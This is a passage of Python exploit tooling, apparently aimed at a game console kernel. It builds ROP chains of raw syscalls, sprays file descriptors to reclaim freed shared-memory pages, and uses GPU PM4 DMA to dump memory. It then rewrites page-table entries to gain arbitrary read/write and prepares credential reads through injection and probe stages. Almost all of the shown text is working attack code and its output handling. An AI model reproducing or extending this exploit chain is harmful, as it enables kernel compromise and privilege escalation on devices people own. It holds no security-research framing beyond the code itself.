            self.sc(r, 29, q['rtmFd'], a + F_REPLY, 0x400, a4=0x80, a5=0,
                    out=rep + 0x18)
            self.sc(r, 6, q['rtmFd'], out=rep + 0x20)
            self.sc(r, 480, q['shmFd'], P756_VPLEN, out=rep + 0x28)
            self.sc(r, 121, q['shmFd'], a + F_IOV, P756_PAGES,
                    out=rep + 0x30)
            self.sc(r, 480, q['xferFd'], P756_SZ, out=rep + 0x38)
            self.sc(r, 4, q['xferFd'], a + F_PAT, P756_SZ, out=rep + 0x40)
            self.sc(r, 478, q['xferFd'], 0, 0, out=rep + 0x48)
            self.sc(r, 480, q['shm2Fd'], P756_VPLEN, out=rep + 0x50)
            s = r.tcp_send(0x58); r.set(s, rep + 0x00)
            # bloque 2: 4 mmaps MAP_FIXED (autor) -> rep 0x58..0x78
            self.sc(r, 477, P756_P, P756_VPLEN, 0x11, a4=0x12,
                    a5=q['shmFd'], out=rep + 0x58)
            s = r.tcp_send(8); r.set(s, rep + 0x58)
            self.sc(r, 477, P756_DST, P756_DST_LEN, 0x33, a4=0x1012,
                    a5=M64, out=rep + 0x60)
            s = r.tcp_send(8); r.set(s, rep + 0x60)
            self.sc(r, 477, P756_CMD, P756_SZ, 0x13, a4=0x1012, a5=M64,
                    out=rep + 0x68)
            s = r.tcp_send(8); r.set(s, rep + 0x68)
            self.sc(r, 477, P756_SRC, P756_SRC_LEN, 0x33, a4=0x1012,
                    a5=M64, out=rep + 0x70)
            s = r.tcp_send(8); r.set(s, rep + 0x70)
            # bloque 3: zero reads (4) + mlock + dupFirst + 150 dups -> 0x78..0xB0
            self.sc(r, 3, q['zeroFd'], P756_DST, P756_DST_LEN,
                    out=rep + 0x78)
            self.sc(r, 3, q['zeroFd'], P756_CMD, P756_SZ, out=rep + 0x80)
            self.sc(r, 3, q['zeroFd'], P756_SRC, P756_SZ, out=rep + 0x88)
            self.sc(r, 3, q['zeroFd'], P756_COPY, 0x1000, out=rep + 0x90)
            self.sc(r, 203, P756_P, P756_VPLEN, out=rep + 0x98)
            self.sc(r, 41, q['zeroFd'], out=rep + 0xA0)
            self.emit_dup_raw(r, q['zeroFd'], 150, out_last=rep + 0xA8)
            s = r.tcp_send(0x38); r.set(s, rep + 0x78)
            # bloque 4: recv PM4 (0x3f00) en CMD -> rep 0xB0
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0xB0)
            s = r.tcp_send(8); r.set(s, rep + 0xB0)
            # bloque 5 (R11ai): submit UNICO del IB completo del autor
            # (arena+F_IBREAD, 576 paginas = 4032 dw, fijado por R0) +
            # nanosleep 50 ms -> rv submit/sleep (8B c/u) + readback
            # DST[0,3,575] (PAT 0x41 si corrio el DMA) -> finish(0x28) +
            # reply 0x400. Sin ladder de counts parciales.
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT, a + F_SUBREAD,
                    out=rep + 0x00)
            s = r.tcp_send(8); r.set(s, rep + 0x00)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x08)
            s = r.tcp_send(8); r.set(s, rep + 0x08)
            for k, pg in enumerate((0, 3, P756_PAGES - 1)):
                r.pop_rdi(P756_DST + pg * P756_SZ)
                r.qw(r.LC + _r.LC_LOAD_RDI)
                self.store(r, rep + 0x10 + k * 8)
            self.finish(r, stage_addr, next_addr, 0x28,
                        extra=[(a + F_REPLY, 0x400)])
            return wrap(r.build(), stage_addr)

        self.send_and_wait(self.cur_stage, build_r1,
                           make_pm4_read(P756_P, P756_DST), 0, timeout=25)

        b = self.recv_n(0x58, 12)
        if len(b) != 0x58:
            print(f'    R1 report missing ({len(b)}B) [rtm/shm 0x58] -> '
                  f'muere en rtm/shm')
            q['stop'] = True
            return False
        v = struct.unpack('<11Q', b)
        for n, val in zip(('rtm_sockopt', 'rtm_write', 'rtm_sleep',
                           'rtm_recv', 'rtm_close'), v[:5]):
            print(f'    R1a {n:12s} = 0x{val:x} ({s64(val)})')
        for n, val in zip(('truncV', 'wAll', 'truncXfer', 'writeXfer',
                           'seekXfer0', 'truncShm2'), v[5:]):
            print(f'    R1b {n:12s} = 0x{val:x} ({s64(val)})')
        q['rtmRecv'] = s64(v[3])
        if (s64(v[5]) != 0 or s64(v[6]) != P756_VPLEN or s64(v[7]) != 0 or
                s64(v[8]) != P756_SZ or s64(v[9]) != 0 or s64(v[10]) != 0):
            print('    R1b sanity failed')
            q['stop'] = True
            return False

        for n, want in (('mmapP', P756_P), ('mmapDST', P756_DST),
                        ('mmapCMD', P756_CMD), ('mmapSRC', P756_SRC)):
            b = self.recv_n(8, 12)
            if len(b) != 8:
                print(f'    R1 report missing ({len(b)}B) [{n} 8] -> '
                      f'muere en mmap {n}')
                q['stop'] = True
                return False
            val = struct.unpack('<Q', b)[0]
            print(f'    R1c {n:12s} = 0x{val:x} ({s64(val)})')
            if val != want:
                print('    R1c sanity failed')
                q['stop'] = True
                return False

        b = self.recv_n(0x38, 12)
        if len(b) != 0x38:
            print(f'    R1 report missing ({len(b)}B) [zero/mlock/dups 0x38] '
                  f'-> muere en R1d/e/f')
            q['stop'] = True
            return False
        v = struct.unpack('<7Q', b)
        for n, val in zip(('zeroDST', 'zeroCMD', 'zeroSRC', 'zeroCPY',
                           'mlockP', 'dupFirst', 'lastDup'), v):
            print(f'    R1d {n:12s} = 0x{val:x} ({s64(val)})')
        if (s64(v[0]) != P756_DST_LEN or s64(v[1]) != P756_SZ or
                s64(v[2]) != P756_SZ or s64(v[3]) != 0x1000 or
                s64(v[4]) != 0 or s64(v[5]) < 0 or s64(v[6]) < 0):
            print('    R1d/e/f sanity failed')
            q['stop'] = True
            return False
        q['firstDup'] = s64(v[5])

        b = self.recv_n(8, 12)
        if len(b) != 8:
            print(f'    R1 report missing ({len(b)}B) [recv_pm4 8] -> '
                  f'muere en R1g')
            q['stop'] = True
            return False
        rv = struct.unpack('<Q', b)[0]
        print(f'    R1g recv_pm4     = 0x{rv:x} ({s64(rv)})')
        if s64(rv) != P756_PM4_BYTES:
            print('    R1g sanity failed')
            q['stop'] = True
            return False

        b = self.recv_n(8, 12)
        if len(b) != 8:
            print(f'    R1h submit report missing ({len(b)}B): {b.hex()} -> '
                  f'muere en el submit 576p/4032dw')
            q['stop'] = True
            return False
        rv = struct.unpack('<Q', b)[0]
        print(f'    R1h submitR2     = 0x{rv:x} ({s64(rv)})')
        if s64(rv) != 0:
            print('    R1h submit sanity failed')
            q['stop'] = True
            return False
        b = self.recv_n(8, 12)
        if len(b) != 8:
            print(f'    R1h sleep report missing ({len(b)}B) tras submit rv=0 '
                  f'-> muerte asincrona (GPU) en el sleep')
            q['stop'] = True
            return False
        rv2 = struct.unpack('<Q', b)[0]
        print(f'    R1h sleepR2      = 0x{rv2:x} ({s64(rv2)})')
        if s64(rv2) != 0:
            print('    R1h sleep sanity failed')
            q['stop'] = True
            return False
        rep = self.recv_n(0x28, 12)
        reply = self.recv_n(0x400, 5)
        if len(rep) != 0x28:
            print(f'    R1h final report missing ({len(rep)}B): {rep.hex()}')
            q['stop'] = True
            return False
        v = struct.unpack('<5Q', rep)
        pat = 0x4141414141414141
        if all(x == pat for x in v[2:]):
            pats = 'PAT OK'
        elif all(x == 0 for x in v[2:]):
            pats = 'NO DMA'
        else:
            pats = 'PARCIAL'
        print(f'    R1h final        = submit 0x{v[0]:x} sleep 0x{v[1]:x}')
        print(f'    R1h dma          = dst0=0x{v[2]:x} dst3=0x{v[3]:x} '
              f'dst575=0x{v[4]:x} ({pats})')
        if s64(v[0]) != 0 or s64(v[1]) != 0:
            print('    R1h final sanity failed')
            q['stop'] = True
            return False
        rl = q.get('rtmRecv', 0)
        sl = p756_find_slide(reply, rl if rl >= 0 else 0)
        q['slide'] = sl['slide']; q['slideCount'] = sl['count']
        q['readSafe'] = (sl['slide'] > 0 and sl['count'] >= 2)
        print(f'    R1 slide=0x{sl["slide"]:x} count={sl["count"]} '
              f'samples={sl["samples"][:4]} readSafe={q["readSafe"]}')
        return True

    def run_r0_to_r15(self, stop_after_r2=False):
        a = self.arena
        # msg etc payload
        ib_r, sub_r, ib_w, sub_w = self.make_structs()
        payload = (self.make_msg() + (b'\x00' * 0x400) + struct.pack('<I', 5) +
                   (b'\x00' * 12) + struct.pack('<QQ', 0, 10_000_000) +
                   struct.pack('<QQ', 0, 50_000_000) + make_pat() +
                   make_iov(a + F_PAT) + ib_r + sub_r + ib_w + sub_w)
        rep = self.send_and_wait('A', self.build_r0, payload, 0xA0, timeout=15)
        sv = self.recv_n(8, 5)
        if len(rep) != 0xA0:
            print(f'    R0 report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<20Q', rep)
        q = self.q
        q['gcFd'] = s64(v[0]); q['shmFd'] = s64(v[1]); q['xferFd'] = s64(v[2])
        q['shm2Fd'] = s64(v[3]); svret = s64(v[4]); q['zeroFd'] = s64(v[5])
        q['rtmFd'] = s64(v[6]); q['pid'] = s64(v[7])
        if len(sv) == 8:
            sv0, sv1 = struct.unpack('<2i', sv)
        else:
            sv0 = sv1 = -1
        q['sv0'] = sv0; q['sv1'] = sv1
        print(f'    R0: pid={q["pid"]} gc={q["gcFd"]} shm={q["shmFd"]}/'
              f'{q["shm2Fd"]} xfer={q["xferFd"]} zero={q["zeroFd"]} '
              f'rtm={q["rtmFd"]} sv={sv0},{sv1} svret={svret}')
        print(f'    R0 load results: msg={s64(v[9])} reply={s64(v[10])} '
              f'pat={s64(v[14])} iov={s64(v[15])} ibR={s64(v[16])} '
              f'subR={s64(v[17])} ibW={s64(v[18])} subW={s64(v[19])}')
        if (q['gcFd'] < 0 or q['shmFd'] < 0 or q['shm2Fd'] < 0 or
                q['xferFd'] < 0 or q['zeroFd'] < 0 or q['rtmFd'] < 0 or
                sv0 < 0 or sv1 < 0):
            print('    R0 setup failed')
            return False

        # ── R1 (R11z: partido en sub-stages con report por bloque) ──
        # 9 sub-stages host-driven (R1pre..R1h); el bloque sin
        # report (0B) nombra el syscall mortal. R1pre testea las
        # 4 VAs fijas (mmap hint sin MAP_FIXED) antes de todo.
        if not self.run_r1_split():
            return False

        # ── R2 ──
        def build_r2(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            q = self.q
            self.sc(r, 121, q['shm2Fd'], a + F_IOV, P756_PAGES, out=rep + 0x00)
            self.sc(r, 477, P756_P2, P756_VPLEN, 0x11, a4=0x12, a5=q['shm2Fd'], out=rep + 0x08)
            self.sc(r, 203, P756_P2, P756_VPLEN, out=rep + 0x10)
            self.emit_dup_raw(r, q['zeroFd'], 240, out_last=rep + 0x18)
            self.finish(r, stage_addr, next_addr, 0x20)
            return wrap(r.build(), stage_addr)
        # R11aa: 12 sub-stages R1 (par) -> cur_stage tras R1 = 'B';
        # usar self.cur_stage (no el 'A' fijo original).
        rep = self.send_and_wait(self.cur_stage, build_r2, b'', 0x20,
                                 timeout=15)
        if len(rep) != 0x20:
            print(f'    R2 report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<4Q', rep)
        print(f'    R2: wAll2=0x{v[0]:x} mmapP2=0x{v[1]:x} '
              f'mlockP2=0x{s64(v[2])} lastdup=0x{v[3]:x} ({s64(v[3])})')
        if (s64(v[0]) != P756_VPLEN or v[1] != P756_P2 or
                s64(v[2]) != 0 or s64(v[3]) < 0):
            print('    R2 sanity failed')
            return False
        q['lastDup'] = s64(v[3])
        q['expectedDups'] = q['lastDup'] - q['firstDup'] + 1
        if stop_after_r2:
            return True

        # ── R3..R7: 588 dups each ──
        for R in range(3, 8):
            def build_r37(stage_addr, next_addr, R=R):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.emit_dup_raw(r, self.q['zeroFd'], P756_DUP_R37,
                                  out_last=rep)
                self.finish(r, stage_addr, next_addr, 8)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build_r37,
                                     b'', 8, timeout=15)
            if len(rep) != 8:
                print(f'    R{R} report missing ({len(rep)}B): {rep.hex()}')
                return False
            last = s64(struct.unpack('<Q', rep)[0])
            print(f'    R{R}: dups+{P756_DUP_R37} last={last}')
            if last < 0:
                print(f'    R{R} dup failed')
                return False

        # ── R8: needPre + dupPreEnd ──
        # Align the pre-free fd count dynamically: last pre-free fd must be
        # 4095 so the first post-free dup (fd 4096) grows the fd table and
        # reclaims a freed donor page.  Probe757 hardcodes firstDup=14.
        first_dup = q['firstDup']
        fixed_pre = 1 + 150 + 240 + P756_DUP_R37 * 5
        # libSceNet has background threads opening/closing fds, so the fd
        # span after 3331 fixed dups is not exactly firstDup+3331.  Measure
        # the current fd with a single probe-dup in R8, then fill up to a
        # target below the 4096 boundary in R9 before freeing the donors.
        print(f'    R8 plan: firstDup={first_dup} fixed_pre={fixed_pre} '
              f'(measuring live fd)')
        def build_r8(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 41, self.q['zeroFd'], out=rep)
            self.finish(r, stage_addr, next_addr, 8)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_r8,
                                 b'', 8, timeout=15)
        if len(rep) != 8:
            print(f'    R8 report missing ({len(rep)}B): {rep.hex()}')
            return False
        q = self.q
        q['preEndFd'] = s64(struct.unpack('<Q', rep)[0])
        print(f'    R8: measured preEndFd={q["preEndFd"]}')
        if q['preEndFd'] < 0:
            return False

        # ── R9a: approach fd boundary, then R9b: exact 4095 -> free -> 4096 ──
        preEnd = q['preEndFd']
        desired_pre_fd = 4050   # leave ~45 dups slack for background fd churn
        d9aCount = desired_pre_fd - preEnd
        if d9aCount < 0:
            d9aCount = 0
        if d9aCount > 1500:
            print(f'    R9: d9aCount too large ({d9aCount})')
            return False
        q['d9aCount'] = d9aCount
        print(f'    R9a plan: preEndFd={preEnd} pre_dups={d9aCount} -> target {desired_pre_fd}')
        def build_r9a(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            q = self.q
            if d9aCount > 1:
                self.emit_dup_raw(r, q['zeroFd'], d9aCount - 1)
            if d9aCount >= 1:
                self.sc(r, 41, q['zeroFd'], out=rep)
            else:
                # zero pre dups: report current last known fd
                self.sc(r, 20, out=rep)  # just a sync syscall; host handles 0 case
            self.finish(r, stage_addr, next_addr, 8)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_r9a, b'', 8, timeout=20)
        if len(rep) != 8:
            print(f'    R9a report missing ({len(rep)}B): {rep.hex()}')
            return False
        last_pre = s64(struct.unpack('<Q', rep)[0])
        if d9aCount == 0:
            last_pre = preEnd
        print(f'    R9a: pre dups={d9aCount} last_fd={last_pre}')

        remaining = 4095 - last_pre
        if remaining < 0 or remaining > 200:
            print(f'    R9b: remaining {remaining} out of range (last_fd={last_pre})')
            return False
        def build_r9b(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            q = self.q
            if remaining > 0:
                self.emit_dup_raw(r, q['zeroFd'], remaining)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x13, out=rep + 0x00)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x33, out=rep + 0x08)
            self.sc(r, 480, q['shmFd'], 0, out=rep + 0x10)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x13, out=rep + 0x18)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x33, out=rep + 0x20)
            self.sc(r, 480, q['shm2Fd'], 0, out=rep + 0x28)
            self.emit_dup_raw(r, q['zeroFd'], P756_R9_D9B, out_last=rep + 0x30)
            self.finish(r, stage_addr, next_addr, 0x38)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_r9b,
                                 b'', 0x38, timeout=20)
        if len(rep) != 0x38:
            print(f'    R9b report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<7Q', rep)
        print(f'    R9b: remaining={remaining} mpc={s64(v[0])} mpg={s64(v[1])} '
              f'tr0={s64(v[2])} mpc2={s64(v[3])} mpg2={s64(v[4])} '
              f'tr2={s64(v[5])} lastdup={s64(v[6])}')
        if (s64(v[0]) != 0 or s64(v[1]) != 0 or s64(v[2]) != 0 or
                s64(v[3]) != 0 or s64(v[4]) != 0 or s64(v[5]) != 0 or
                s64(v[6]) < 0):
            print('    R9b sanity failed')
            return False

        # ── R10..R14 ──
        for R in range(10, 15):
            cnt = P756_R10_DUP if R == 10 else 680
            def build_r10(stage_addr, next_addr, cnt=cnt):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.emit_dup_raw(r, self.q['zeroFd'], cnt, out_last=rep)
                self.finish(r, stage_addr, next_addr, 8)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build_r10,
                                     b'', 8, timeout=20)
            if len(rep) != 8:
                print(f'    R{R} report missing ({len(rep)}B): {rep.hex()}')
                return False
            last = s64(struct.unpack('<Q', rep)[0])
            print(f'    R{R}: dups+{cnt} last={last}')
            if last < 0:
                return False

        # ── R15: dups 98+41+1, submit both PM4 reads, dump DST 18MB ──
        def build_r15(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            q = self.q
            self.emit_dup_raw(r, q['zeroFd'], 98)
            self.emit_dup_raw(r, q['zeroFd'], 41)
            self.sc(r, 41, q['zeroFd'], out=rep + 0x00)
            # recv pm4 P->DST+VPLEN, submit; recv pm4P2 P2->DST, submit
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0x08)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT, a + F_SUBREAD, out=rep + 0x10)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x18)
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0x20)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT, a + F_SUBREAD, out=rep + 0x28)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x30)
            # report first, then dump DST in 1MB chunks
            extra = [(P756_DST + i * 0x100000, 0x100000) for i in range(18)]
            self.finish(r, stage_addr, next_addr, 0x38, extra=extra)
            return wrap(r.build(), stage_addr)
        pm4a = make_pm4_read(P756_P, P756_DST + P756_VPLEN)
        pm4b = make_pm4_read(P756_P2, P756_DST)
        rep = self.send_and_wait(self.cur_stage, build_r15,
                                 pm4a + pm4b, 0x38, timeout=20)
        if len(rep) != 0x38:
            print(f'    R15 report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<7Q', rep)
        q = self.q
        q['lastDup'] = s64(v[0])
        q['expectedDups'] = q['lastDup'] - q['firstDup'] + 1
        print(f'    R15: dupEnd={q["lastDup"]} range={q["firstDup"]}..{q["lastDup"]} '
              f'({q["expectedDups"]}) recvA={s64(v[1])} subA={s64(v[2])} '
              f'slpA={s64(v[3])} recvB={s64(v[4])} subB={s64(v[5])} slpB={s64(v[6])}')
        dst = self.recv_n(P756_DST_LEN, 120)
        print(f'    R15: DST dump received {len(dst)}/{P756_DST_LEN} bytes')
        if len(dst) != P756_DST_LEN:
            return False
        if not self.scan_and_report('R15', dst, 24):
            return False
        # setup exploit + injection + probe + cred/static when a tail exists
        ready = self.setup_exploit(self.scan_c1, self.scan_c2, 24,
                                   q.get('expectedDups', P756_TOTAL_DUPS))
        if not ready:
            ready = self.run_tail_retries()
        if ready:
            print(f'    note: {q.get("note")}')
            if not self.run_inject_probe():
                print('    injection/probe failed')
                return False
            if not self.run_probe_and_read():
                print('    probe/cred/static failed')
                return False
        return True

    # ── PTE-page experiment ──────────────────────────────────────────
    def _dump_donors(self, label='pte'):
        """GPU-read P/P2 donor windows into DST and return raw 18MB."""
        a = self.arena; q = self.q
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0x00)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                    a + F_SUBREAD, out=rep + 0x08)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x10)
            self.recv_into(r, P756_CMD, P756_PM4_BYTES, out=rep + 0x18)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                    a + F_SUBREAD, out=rep + 0x20)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x28)
            extra = [(P756_DST + i * 0x100000, 0x100000) for i in range(18)]
            self.finish(r, stage_addr, next_addr, 0x30, extra=extra)
            return wrap(r.build(), stage_addr)
        pm4a = make_pm4_read(P756_P, P756_DST + P756_VPLEN)
        pm4b = make_pm4_read(P756_P2, P756_DST)
        rep = self.send_and_wait(self.cur_stage, build, pm4a + pm4b,
                                 0x30, timeout=25)
        if len(rep) != 0x30:
            print(f'    {label}: dump report missing ({len(rep)}B): {rep.hex()}')
            return None
        v = struct.unpack('<6Q', rep)
        print(f'    {label}: recvA={s64(v[0])} subA={s64(v[1])} slpA={s64(v[2])} '
              f'recvB={s64(v[3])} subB={s64(v[4])} slpB={s64(v[5])}')
        if any(s64(v[i]) != 0 for i in (1, 2, 4, 5)):
            print(f'    {label}: GPU dump syscall failure')
            return None
        dst = self.recv_n(P756_DST_LEN, 120)
        print(f'    {label}: DST dump received {len(dst)}/{P756_DST_LEN}')
        if len(dst) != P756_DST_LEN:
            return None
        return dst

    def _gpu_write_page(self, region, pg, page, label='ptewrite'):
        """GPU-write a 16KB page into donor VA (region c2=P2, c1=P)."""
        q = self.q; a = self.arena
        dst_base = (P756_P2 if region == 'c2' else P756_P) + pg * P756_SZ
        desc = make_pm4_write(P756_SRC, dst_base)
        payload = bytes(page) + desc
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.recv_into(r, P756_SRC, P756_SZ, out=rep + 0x00)
            self.recv_into(r, P756_CMD, 0x1c, out=rep + 0x08)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                    a + F_SUBWRITE, out=rep + 0x10)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x18)
            self.finish(r, stage_addr, next_addr, 0x20)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, payload, 0x20,
                                 timeout=15)
        if len(rep) != 0x20:
            print(f'    {label}: report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<4Q', rep)
        ok = (s64(v[0]) == P756_SZ and s64(v[1]) == 0x1c and
              s64(v[2]) == 0 and s64(v[3]) == 0)
        print(f'    {label}: recv={s64(v[0])}/{s64(v[1])} submit={s64(v[2])} '
              f'sleep={s64(v[3])} ok={ok}')
        return ok

    def _scan_pte_pages(self, dst):
        """Find donor pages whose 4KB window looks like a low-density PTE page."""
        def pte_phys(e):
            if e == 0 or (e & 1) == 0:
                return 0
            hi = e >> 52
            if hi not in (0, 0x800):
                return 0
            phys = e & 0x000FFFFFFFFFF000
            if phys == 0 or phys >= 0x10000000000:
                return 0
            return phys
        out = {'marker': [], 'zero': [], 'pte': []}
        for region, regoff in (('c2', 0), ('c1', P756_VPLEN)):
            rb = dst[regoff:regoff + P756_VPLEN]
            for pg in range(P756_PAGES):
                page = rb[pg * P756_SZ:(pg + 1) * P756_SZ]
                if page[0] == PTE_MARKER and page[1:64] == bytes([PTE_MARKER]) * 63:
                    out['marker'].append((region, pg))
                    continue
                if page[0] == 0 and page[1:64] == b'\x00' * 63:
                    out['zero'].append((region, pg))
                    continue
                for win in range(0, P756_SZ, 0x1000):
                    ents = [u64(page, win + i * 8) for i in range(512)]
                    pres = []
                    nonzero = 0
                    for i, e in enumerate(ents):
                        if e:
                            nonzero += 1
                            p = pte_phys(e)
                            if p:
                                pres.append((i, e, p))
                    if 1 <= len(pres) <= 16 and nonzero <= 24:
                        slots = [x[0] for x in pres]
                        out['pte'].append({
                            'region': region, 'pg': pg, 'win': win,
                            'entries': ents, 'pres': pres,
                            'nonzero': nonzero, 'slots': slots,
                            'page': page})
        return out

    def run_pte_experiment(self):
        """Attempt deterministic ARW via donor page reused as a PTE page."""
        q = self.q; a = self.arena
        # 1. free both 9MB shm donors (same as R9b)
        def build_free(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x13, out=rep + 0x00)
            self.sc(r, 74, P756_P, P756_VPLEN, 0x33, out=rep + 0x08)
            self.sc(r, 480, q['shmFd'], 0, out=rep + 0x10)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x13, out=rep + 0x18)
            self.sc(r, 74, P756_P2, P756_VPLEN, 0x33, out=rep + 0x20)
            self.sc(r, 480, q['shm2Fd'], 0, out=rep + 0x28)
            self.finish(r, stage_addr, next_addr, 0x30)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_free, b'', 0x30,
                                 timeout=15)
        if len(rep) != 0x30:
            print(f'    pte: free report missing ({len(rep)}B)')
            return False
        v = struct.unpack('<6Q', rep)
        print('    pte: free mprotect/trunc: ' +
              ' '.join(f'{s64(x)}' for x in v))
        if any(s64(x) != 0 for x in v):
            print('    pte: donor free failed')
            return False

        # 2. mmap a 512MB anonymous region; fault two 16KB pages per 2MB
        # chunk (page A zero from /dev/zero, page B 0xAA via memset).
        def build_alloc(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.clear_r9(r)
            self.sc(r, 477, PTE_MAP_VA, PTE_MAP_LEN, 3, a4=0x1012,
                    a5=M64, out=rep + 0x00)
            for i in range(PTE_CHUNKS):
                base = PTE_MAP_VA + i * PTE_CHUNK_SIZE
                self.sc(r, 3, q['zeroFd'], base, P756_SZ)
                self.sc(r, 3, q['zeroFd'], base + P756_SZ, P756_SZ)
                r.align()
                r.pop_rdi(base + P756_SZ)
                r.pop_rsi(PTE_MARKER)
                r.pop_rdx(P756_SZ)
                r.qw(self.LC + LC_MEMSET_OFF)
            self.sc(r, 20, out=rep + 0x08)  # getpid sync
            self.finish(r, stage_addr, next_addr, 0x10)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_alloc, b'', 0x10,
                                 timeout=40)
        if len(rep) != 0x10:
            print(f'    pte: alloc report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<2Q', rep)
        print(f'    pte: alloc mmap=0x{v[0]:x} pid={s64(v[1])} '
              f'chunks={PTE_CHUNKS} map_len=0x{PTE_MAP_LEN:x}')
        if v[0] != PTE_MAP_VA:
            print('    pte: mmap failed')
            return False

        # 3. dump donors and inspect
        dst = self._dump_donors('pte1')
        if dst is None:
            return False
        scan = self._scan_pte_pages(dst)
        print(f'    pte scan: marker_data_pages={len(scan["marker"])} '
              f'zero_pages={len(scan["zero"])} pte_candidates={len(scan["pte"])}')
        if scan['marker']:
            print(f'      marker pages sample: {scan["marker"][:8]}')
        # choose candidate matching our two 16KB touches: present slots 0..7
        cands = scan['pte']
        for c in cands[:12]:
            print(f'      cand {c["region"]}:p{c["pg"]} win=0x{c["win"]:x} '
                  f'nz={c["nonzero"]} slots={c["slots"]} '
                  f'phys={[hex(x[2]) for x in c["pres"]]}')
        good = [c for c in cands
                if all(s in c['slots'] for s in range(8)) and len(c['slots']) == 8]
        print(f'    pte scan: matching slot0..7 candidates={len(good)}')
        if not good:
            print('    pte: no matching PTE page found in donor window')
            return True
        c = good[0]
        ents = list(c['entries'])
        win = c['win']
        page = bytearray(c['page'])
        # redirect page B (slots 4..7) to page A's physical pages (slots 0..3)
        for k in range(4):
            src = struct.pack('<Q', ents[k])
            page[win + (4 + k) * 8: win + (4 + k) * 8 + 8] = src
        print(f'    pte: swap candidate {c["region"]}:p{c["pg"]} win=0x{win:x} '
              f'slots4..7:=slots0..3')
        if not self._gpu_write_page(c['region'], c['pg'], page, 'ptewrite'):
            return False

        # 4. flush TLB by changing then restoring protection
        def build_flush(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 74, PTE_MAP_VA, PTE_MAP_LEN, 1, out=rep + 0x00)
            self.sc(r, 74, PTE_MAP_VA, PTE_MAP_LEN, 3, out=rep + 0x08)
            self.finish(r, stage_addr, next_addr, 0x10)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_flush, b'', 0x10,
                                 timeout=20)
        if len(rep) != 0x10:
            print(f'    pte: flush report missing ({len(rep)}B)')
            return False
        v = struct.unpack('<2Q', rep)
        print(f'    pte: flush mprotect R/RW rets={s64(v[0])},{s64(v[1])}')

        # 5. read page B first 16B of every chunk; target chunk changes 0xAA->0
        changed = []
        n = PTE_CHUNKS
        per = 128
        for start in range(0, n, per):
            end = min(n, start + per)
            extras = [(PTE_MAP_VA + i * PTE_CHUNK_SIZE + P756_SZ, 16)
                      for i in range(start, end)]
            def build_rb(stage_addr, next_addr, extras=extras):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.sc(r, 20, out=rep)
                self.finish(r, stage_addr, next_addr, 8, extra=extras)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build_rb, b'', 8,
                                     timeout=20)
            if len(rep) != 8:
                print(f'    pte: readback report missing in {start}..{end}')
                return False
            blob = self.recv_n(len(extras) * 16, 20)
            if len(blob) != len(extras) * 16:
                print(f'    pte: readback blob short {len(blob)}/{len(extras)*16}')
                return False
            for j, i in enumerate(range(start, end)):
                b0 = blob[j * 16]
                if b0 != PTE_MARKER:
                    changed.append((i, b0))
        print(f'    pte: readback non-marker chunks={len(changed)} '
              f'sample={changed[:12]}')
        if changed:
